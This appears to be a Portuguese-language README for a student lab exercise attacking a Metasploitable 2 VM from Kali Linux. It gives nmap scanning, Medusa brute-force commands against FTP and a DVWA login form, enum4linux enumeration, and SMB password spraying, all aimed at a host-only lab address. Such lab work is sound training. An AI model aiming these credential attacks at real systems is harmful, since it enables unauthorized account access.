# Desafio-DIO-FTP-DVWA-PasswordSpraying
projeto Dio

Foi configurados as VMs Kali linux e Metasploitable 2, com rede interna 'host only' nas duas.

FORÇA BRUTA EM FTP.

Após a configuração foi feito um teste para vermos quais portas estavam abertas dentro da maquina vulneravel para isso utilizamos o codigo:

nmap -sV -p 21,22,80,139,445 192.168.56.101 (esse codigo nos mostra quais portas estão abertas e qual a versão dos sistemas)

Apos isso comecei a executar os ataques simulados dentro do kali linux (Força bruta em FTP) criando arquivos txt de usuarios e senhas para realizar a simulaçao de ataque, para isso foram usados os seguintes codigos:

echo -e "user\nadmin\nmsfadmin\nadmin\nroot" > users.txt
echo -e "123456\npassword\nqwerty\nmsfadmin" > pass.txt

apos isso vamos usar o medusa para realizar a leitura desses arquivos e realizar o ataque para isso utilizamos o seguinte codigo:

medusa -h 192.168.56.101 -U users.txt -P pass.txt -M ftp -t 6

ele nos retorna com todas as tentativas de entrada no sistema e nos mostra qual delas foi um sucesso, apos isso tentamos entrar pelo kali na outra maquina virtual com o seguinte codigo:

ftp 192.168.56.101 (ele vai retornar pedindo a senha e o usuario e como ja temos isso no codigo anterior conseguimos entrar).

FORMULARIO WEB (DVWA)

Comecaremos com o site desse formulario web para podermos utilizar o codigo:

medusa -h 192.168.56.101 -U users.txt -P pass.txt -M http \         
-m PAGE：'/dvwa/login.php' \
-m FORM：'username=^USER^&password=^PASS^&login=Login' \
-m 'FAIL=Login failed' -t 6

Lembrando que utilizaremos as listas de usuarios e senhas anteriores criadas. esse codigo gera varias entradas de combinações de usuarios e senhas ate realizar a primeira entrada bem sucedida, apos isso tentamos colocar a senha no site e assim conseguimos realizar a entrada em um login administrativo.

PASSWORD SPRAYING NO SMB

Nessa etapa realizaremos uma enumeração utilizando a ferramenta enum4linux, criando um txt das infomrações que precisamos para realizar esse ataque.

enum4linux -a 192.168.56.101 | tee enum4_output.txt

Apos a execução desse codigo ira aparecer muitas informações mais as que precisamos mais e a de usuarios.

para abrirmos o arquivo que acabamos de criar utilizaremos o seguinte codigo:

less enum4_output.txt

nele que conseguimos ver os arquivos de users.

No proximo passo realizaremos a criação das wordlists de usuarios e senhas que vamos criar a partir das infomraçoes anteriores. Utilizaremos o seguintes codigos:

echo -e "user\nmsfadmin\nservice" > smb_users.txt
echo -e "password\n123456\nWelcome123\nmsfadmin" > senhas_spray.txt

apos isso utilizaremos esses arquivos dentro do medusa para realizar esse ataque com os dados que coseguimos, para isso utilizaremos o seguinte codigo:

medusa -h 192.168.56.101 -U smb_users.txt -P senhas_spray.txt -M smbnt -t 2 -T 50

Depois de utilizado ele vai retornar com as informações de sucesso ou falha, nesse codigo ele vai utilizar varias senhas para usuarios diferentes em certas quantidades de tempo, apos verificar qual usuario e senha foi bem sucedida utilizamos ela para entrar.

Para isso vamos testar o acesso utilizando o usuario e a senha com o seguinte codigo:

smbclient -L //192.168.56.101 -U msfadmin

Retornando com o pedido da senha e assim concluindo o processo de entrada no serviço dentro do metasploitable
